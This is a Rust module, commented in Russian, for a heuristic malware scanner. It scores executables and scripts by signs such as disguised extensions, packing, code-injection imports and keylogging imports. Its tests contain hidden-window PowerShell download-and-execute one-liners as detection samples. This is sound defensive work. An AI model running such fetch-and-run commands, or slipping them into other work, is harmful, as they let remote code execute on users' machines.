//! Собственная эвристика. Каждый признак добавляет баллы и понятную причину.
//! Один признак никогда не даёт срабатывания сам по себе, кроме явного вымогательства.

use crate::pe::{entropy, section_data, Pe};
use aho_corasick::{AhoCorasick, AhoCorasickBuilder};
use std::collections::HashMap;
use std::path::Path;
use std::sync::LazyLock;

pub const THRESHOLD: u32 = 60;
const MAX_SCRIPT: usize = 2 * 1024 * 1024;
const ENTROPY_SAMPLE: usize = 1024 * 1024;

#[derive(Debug, Clone, Copy, PartialEq)]
pub enum Kind {
    Pe,
    Script,
    /// Может нести угрозу, но проверяется только по хешу: архивы, документы, образы.
    Container,
    Other,
}

const SCRIPT_EXT: &[&str] = &["ps1", "psm1", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "bat", "cmd", "lnk"];
const CONTAINER_EXT: &[&str] = &[
    "zip", "rar", "7z", "cab", "iso", "img", "jar", "apk", "msi", "msix", "chm", "pdf", "rtf", "doc", "docm", "docx",
    "xls", "xlsm", "xlsb", "xlsx", "ppt", "pptm", "pptx", "one", "xll", "py", "pyw", "sh", "elf",
];
/// Расширения, под которые чаще всего маскируют программы.
const DECOY_EXT: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "jpg", "jpeg", "png", "gif", "mp3", "mp4", "avi",
    "zip", "rar",
];
const RUNNABLE_EXT: &[&str] = &["exe", "scr", "com", "pif", "bat", "cmd", "vbs", "js", "hta", "lnk", "ps1"];

fn ext(path: &Path) -> String {
    path.extension().map(|e| e.to_string_lossy().to_ascii_lowercase()).unwrap_or_default()
}

pub fn classify(path: &Path, head: &[u8]) -> Kind {
    if head.starts_with(b"MZ") {
        return Kind::Pe;
    }
    let e = ext(path);
    if SCRIPT_EXT.contains(&e.as_str()) {
        return Kind::Script;
    }
    const MAGIC: &[&[u8]] =
        &[b"PK\x03\x04", b"Rar!", b"7z\xbc\xaf", b"MSCF", b"%PDF", b"{\\rtf", b"\x7fELF", b"\xd0\xcf\x11\xe0"];
    if CONTAINER_EXT.contains(&e.as_str()) || MAGIC.iter().any(|m| head.starts_with(m)) {
        return Kind::Container;
    }
    Kind::Other
}

#[derive(Debug, Default, Clone)]
pub struct Verdict {
    pub score: u32,
    pub reasons: Vec<String>,
}

impl Verdict {
    fn add(&mut self, points: u32, reason: impl Into<String>) {
        self.score += points;
        self.reasons.push(reason.into());
    }
}

pub fn evaluate(kind: Kind, path: &Path, head: &[u8]) -> Verdict {
    let mut v = Verdict::default();
    match kind {
        Kind::Pe => {
            // «MZ» бывает и в случайных данных. Программой считаем только то, что разобралось.
            let Some(pe) = Pe::parse(head) else { return v };
            check_name(path, &mut v);
            check_pe(&pe, head, &mut v);
            let e = ext(path);
            if DECOY_EXT.contains(&e.as_str()) {
                v.add(45, format!("Программа замаскирована под файл .{e}"));
            }
        }
        Kind::Script => {
            check_name(path, &mut v);
            check_script(head, &mut v);
        }
        Kind::Container | Kind::Other => {}
    }
    if v.score > 0 && crate::paths::startup_dir().is_some_and(|d| path.starts_with(d)) {
        v.add(10, "Находится в автозагрузке");
    }
    v
}

fn check_name(path: &Path, v: &mut Verdict) {
    let name = path.file_name().unwrap_or_default().to_string_lossy().to_lowercase();
    if name.contains('\u{202e}') {
        v.add(60, "Имя содержит символ, который скрывает настоящее расширение");
    }
    let mut parts = name.rsplit('.');
    if let (Some(last), Some(prev), Some(_)) = (parts.next(), parts.next(), parts.next()) {
        // Ярлык на документ законно называется «отчёт.pdf.lnk».
        if last != "lnk" && RUNNABLE_EXT.contains(&last) && DECOY_EXT.contains(&prev.trim()) {
            v.add(45, format!("Двойное расширение .{}.{last}", prev.trim()));
        }
    }
}

fn check_pe(pe: &Pe, data: &[u8], v: &mut Verdict) {
    const PACKERS: &[&str] =
        &["UPX0", "UPX1", ".MPRESS1", ".MPRESS2", ".aspack", ".themida", ".vmp0", ".vmp1", ".enigma1", ".petite"];

    if pe.sections.iter().any(|s| s.exec() && s.write()) {
        v.add(15, "Секция открыта и для записи, и для исполнения");
    }
    if let Some(s) = pe.sections.iter().find(|s| PACKERS.contains(&s.name.as_str())) {
        v.add(10, format!("Код упакован ({})", s.name));
    }
    let packed = pe.sections.iter().filter(|s| s.exec()).any(|s| {
        let code = section_data(data, s);
        code.len() >= 16 * 1024 && entropy(&code[..code.len().min(ENTROPY_SAMPLE)]) > 7.3
    });
    if packed {
        v.add(20, "Исполняемый код сжат или зашифрован");
    }
    if pe.entry != 0 && !pe.dotnet && !pe.sections.is_empty() {
        match pe.entry_section() {
            None => v.add(20, "Точка входа лежит вне секций"),
            Some(i) if i > 0 && i + 1 == pe.sections.len() && pe.sections[i].write() => {
                v.add(20, "Точка входа в последней секции, открытой для записи")
            }
            Some(_) => {}
        }
    }
    if !pe.imports_known {
        return;
    }
    if !pe.dll && !pe.dotnet && pe.import_count < 8 && data.len() > 20 * 1024 {
        v.add(10, "Почти нет импортируемых функций");
    }
    let has = |names: &[&str]| pe.imports.iter().any(|i| names.contains(&i.as_str()));
    if has(&["VirtualAllocEx", "NtMapViewOfSection"])
        && has(&["WriteProcessMemory", "NtWriteVirtualMemory"])
        && has(&["CreateRemoteThread", "QueueUserAPC", "SetThreadContext", "NtCreateThreadEx"])
    {
        v.add(30, "Умеет внедрять код в другие процессы");
    }
    if has(&["SetWindowsHookExA", "SetWindowsHookExW"]) && has(&["GetAsyncKeyState", "GetKeyboardState"]) {
        v.add(10, "Умеет перехватывать нажатия клавиш");
    }
    if has(&["URLDownloadToFileA", "URLDownloadToFileW"])
        && has(&["WinExec", "ShellExecuteA", "ShellExecuteW", "CreateProcessA", "CreateProcessW"])
    {
        v.add(30, "Загружает файлы и сразу их запускает");
    }
    if has(&["CryptEncrypt", "BCryptEncrypt"])
        && has(&["FindNextFileA", "FindNextFileW"])
        && has(&["MoveFileExA", "MoveFileExW", "DeleteFileA", "DeleteFileW"])
        && has(&["GetLogicalDrives", "GetLogicalDriveStringsA", "GetLogicalDriveStringsW"])
    {
        v.add(15, "Умеет шифровать файлы на всех дисках");
    }
}

struct Rule {
    group: String,
    points: u32,
    reason: String,
}

static RULES: LazyLock<(AhoCorasick, Vec<Rule>)> = LazyLock::new(|| {
    let mut patterns: Vec<Vec<u8>> = Vec::new();
    let mut rules = Vec::new();
    for line in include_str!("../rules/script.rules").lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        // «\|» внутри образца означает обычную вертикальную черту.
        let line = line.replace("\\|", "\u{1}");
        let cols: Vec<String> = line.split('|').map(|c| c.trim().replace('\u{1}', "|")).collect();
        let [group, points, pattern, reason] = &cols[..] else { panic!("правило: {line}") };
        patterns.push(match pattern.strip_prefix("hex:") {
            Some(h) => hex::decode(h).expect("hex в правиле"),
            None => pattern.as_bytes().to_vec(),
        });
        rules.push(Rule {
            group: group.clone(),
            points: points.parse().expect("баллы в правиле"),
            reason: reason.clone(),
        });
    }
    let ac = AhoCorasickBuilder::new().ascii_case_insensitive(true).build(&patterns).expect("правила");
    (ac, rules)
});

fn check_script(data: &[u8], v: &mut Verdict) {
    let data = &data[..data.len().min(MAX_SCRIPT)];
    // Ярлыки и многие скрипты хранят текст в UTF-16. Без нулевых байтов он читается как ASCII.
    let squeezed: Vec<u8>;
    let zeros = data.iter().take(4096).filter(|b| **b == 0).count();
    let text = if zeros * 8 > data.len().min(4096) {
        squeezed = data.iter().copied().filter(|b| *b != 0).collect();
        &squeezed
    } else {
        data
    };

    let (ac, rules) = &*RULES;
    let mut best: HashMap<&str, &Rule> = HashMap::new();
    for m in ac.find_overlapping_iter(text) {
        let r = &rules[m.pattern().as_usize()];
        let slot = best.entry(&r.group).or_insert(r);
        if r.points > slot.points {
            *slot = r;
        }
    }
    let mut hits: Vec<&Rule> = best.into_values().collect();
    hits.sort_by(|a, b| b.points.cmp(&a.points).then(a.group.cmp(&b.group)));
    for r in hits {
        v.add(r.points, r.reason.clone());
    }
    // Длинный Base64 сам по себе безобиден, это бывают картинки. Важен он рядом с другими признаками.
    if v.score > 0 && longest_base64(text) > 2000 {
        v.add(15, "Содержит большой закодированный блок");
    }
}

fn longest_base64(text: &[u8]) -> usize {
    let is_b64 = |b: &u8| b.is_ascii_alphanumeric() || *b == b'+' || *b == b'/';
    text.split(|b| !is_b64(b)).map(<[u8]>::len).max().unwrap_or(0)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::pe::tests::build_pe;

    fn script(name: &str, text: &str) -> Verdict {
        evaluate(Kind::Script, Path::new(name), text.as_bytes())
    }

    #[test]
    fn flags_combined_script_techniques() {
        let v = script("a.ps1", "powershell -W Hidden ; IEX (New-Object Net.WebClient).DownloadString('http://x')");
        assert!(v.score >= THRESHOLD, "{v:?}");
        assert_eq!(v.reasons.len(), 3);
    }

    #[test]
    fn utf16_script_is_read() {
        let text = "start -w hidden; iex (x).downloadstring('y')";
        let raw: Vec<u8> = text.encode_utf16().flat_map(u16::to_le_bytes).collect();
        assert!(evaluate(Kind::Script, Path::new("a.ps1"), &raw).score >= THRESHOLD);
    }

    #[test]
    fn ordinary_scripts_stay_clean() {
        for (n, t) in [
            ("install.ps1", "Invoke-Expression ((New-Object Net.WebClient).DownloadString('https://get.x'))"),
            ("app.js", "const a = Buffer.from(x, 'base64'); fetch('/api').then(r => r.json())"),
            ("build.bat", "@echo off\r\ncargo build --release\r\nschtasks /create /tn x"),
            ("run.cmd", "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -File tray.ps1"),
        ] {
            let v = script(n, t);
            assert!(v.score < THRESHOLD, "{n}: {v:?}");
        }
    }

    #[test]
    fn repeated_technique_counts_once() {
        let v = script("a.ps1", &"frombase64string gzipstream ".repeat(50));
        assert_eq!(v.score, 20);
    }

    #[test]
    fn pe_signals() {
        let clean = build_pe(&["CreateFileW", "VirtualAlloc"], 0x6000_0020, &[0x90; 64]);
        assert_eq!(evaluate(Kind::Pe, Path::new("tool.exe"), &clean).score, 0);

        let inject =
            build_pe(&["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"], 0xe000_0020, &[0x90; 64]);
        // Инъекция и секция RWX встречаются у отладчиков: без маскировки это ещё не угроза.
        assert!(evaluate(Kind::Pe, Path::new("debugger.exe"), &inject).score < THRESHOLD);
        assert!(evaluate(Kind::Pe, Path::new("invoice.pdf.exe"), &inject).score >= THRESHOLD);
        assert!(evaluate(Kind::Pe, Path::new("photo.jpg"), &inject).score >= THRESHOLD);
    }

    #[test]
    fn random_mz_data_is_not_a_program() {
        assert_eq!(evaluate(Kind::Pe, Path::new("x.jpg"), b"MZ just text").score, 0);
    }

    #[test]
    fn version_in_name_is_not_double_extension() {
        let mut v = Verdict::default();
        for n in ["setup.1.2.exe", "report.pdf.lnk", "my.app.exe", "doc.exe"] {
            check_name(Path::new(n), &mut v);
        }
        assert_eq!(v.score, 0);
        check_name(Path::new("счёт.pdf   .exe"), &mut v);
        assert_eq!(v.score, 45);
    }
}
